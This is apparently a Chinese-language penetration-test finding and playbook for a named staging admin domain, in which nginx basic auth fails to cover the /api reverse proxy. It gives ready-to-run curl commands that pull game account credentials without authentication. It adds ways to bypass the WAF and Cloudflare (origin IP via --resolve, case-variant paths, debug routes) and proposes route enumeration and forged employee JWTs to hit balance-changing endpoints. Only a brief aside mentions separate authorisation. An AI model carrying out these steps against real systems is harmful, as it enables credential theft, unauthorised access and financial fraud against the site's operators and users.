# 后台 staging 域名：nginx basic auth 未覆盖 /api 反代 → 零凭据读取后台 API

## 结论

后台前端被 nginx `auth_basic` 挡住（401 + `www-authenticate: Basic realm="GTOA Staging"`），
但同一 server 里 `/api` 前缀被单独 location 反向代理到 Express 后端，**没有继承 auth_basic**。
结果：整个后台 API 命名空间从公网零认证可达。

- 无额外鉴权的配置类接口直接出数据：`GET /api/v1/games` → 200，
  `{"statusCode":200,"success":true,"data":{"games":[{...,"creds":{"username":"<REDACTED>","password":"<REDACTED>"},"automationStrategyKey":"...","link":"...","_id":"..."}]}}`
  （实测 100 条、79576 字节）
- 敏感业务接口仍有 Bearer + RBAC：`GET /api/v1/withdrawal-requests/admin/all` → 401
  `{"statusCode":401,"data":null,"success":false,"errors":[],"message":"Unauthorized request"}`
- 401 vs 404 差分可以枚举后台路由是否存在。

## 前置条件

1. 目标是后台/运营域（常见命名：admin、adminstaging、bo、backoffice、dashboard、manage、
   `<env>-admin` 等），不是玩家站。
2. 前端根路径返回 401 且带 `www-authenticate: Basic ...`（或 302 到统一登录、CF Access 页）。
3. 同主机 `/api`、`/api/v1`、`/backend` 等前缀返回 JSON 而不是同一张 401 页面。

## 复现步骤（只读）

```bash
H=https://adminstaging-new.gtoarcade.com

# ① 基线：确认前端被 basic auth 保护
curl -sk -D - -o /dev/null "$H/"
# 期望  HTTP/2 401
#       www-authenticate: Basic realm="GTOA Staging"
#       content-length: 172

# ② 绕过：/api 前缀不带任何 Authorization / Cookie
curl -sk "$H/api/v1/games" -o games.json -w '%{http_code} %{size_download}\n'
# 命中  200 79576
#       content-type: application/json
#       body.data.games[*] 含 creds{username,password} / automationStrategyKey / link / _id

# ③ 交叉验证：同一后端在另一个 staging 域名上响应字节级一致
curl -sk https://staging-new.gtoarcade.com/api/v1/games | shasum -a 256
shasum -a 256 games.json
# 两者 sha256 相同（本靶 e32d351d249b68787802dc9c83336b2f065bed731992fbee186beef86f71aa53）
# ⇒ 说明多个前端域名共用同一后端，basic auth 只是其中一层壳

# ④ 边界确认：/api 面可达但业务鉴权仍在
curl -sk -o /dev/null -w '%{http_code}\n' "$H/api/v1/withdrawal-requests/admin/all"
# 401，响应体是 JSON 信封（Unauthorized request）而不是 basic auth 的 HTML 401
curl -sk -o /dev/null -w '%{http_code}\n' "$H/api/v1/definitely-not-exists-xyz"
# 404 ⇒ 401/404 差分可枚举后台路由
```

## 判据

必须三条同时成立：

1. `GET /` 是 401 且 `www-authenticate: Basic`（证明保护层存在）；
2. 同主机 `/api/...` 返回 `200` + `application/json` + 结构化业务数据（证明保护层未覆盖）；
3. 两者响应体形态不同（JSON 信封 vs basic auth 挑战），不能是同一条 nginx 规则的不同表现。

## 失败时的常见原因

- 拿到的是 Cloudflare/WAF 的 403/1020 挑战页而不是源站 401 → 换出口 IP 或用
  `--resolve <host>:443:<回源IP>` 直打源站；本机有系统代理时加 `--noproxy '*'`。
- `/api/v1/games` 404 → 前缀不是 `/api`，从后台前端 bundle 里 grep
  (`baseURL|/api/v[0-9]|axios.create`) 拿到真实前缀后再试。
- `/api/...` 也 401 → 这层反代继承了 auth_basic（或后端自身要求 Bearer），
  此时可试未带凭据的 OPTIONS/HEAD、路径大小写变体（`/API/v1/...`，大小写路由差异在本生态
  已被证实可绕 GEO/WAF 规则）、以及 `/api-docs`、`/swagger`、`/health`、`/metrics` 这类
  无鉴权调试路由。
- 返回 200 但是 SPA 的 index.html（几百字节）→ 假命中，检查 content-type 是否为 JSON。

## 影响与后续

- 直接泄露游戏侧账号凭据、自动化策略键、入口 URL、内部对象 id：可用于第三方游戏后台
  登录尝试、策略逆向、以及伪造业务对象引用。
- 后台 API 面暴露后，可继续做：路由枚举（401/404）、错误回显捡漏（NestJS/Express 异常
  过滤器常回吐 ORM/校验库原文）、以及配合该生态已知的 JWT 弱密钥问题构造员工角色 token
  去调审批/改写余额类接口（均需单独授权验证，验证写操作前先用不存在的 id 做无副作用探针）。
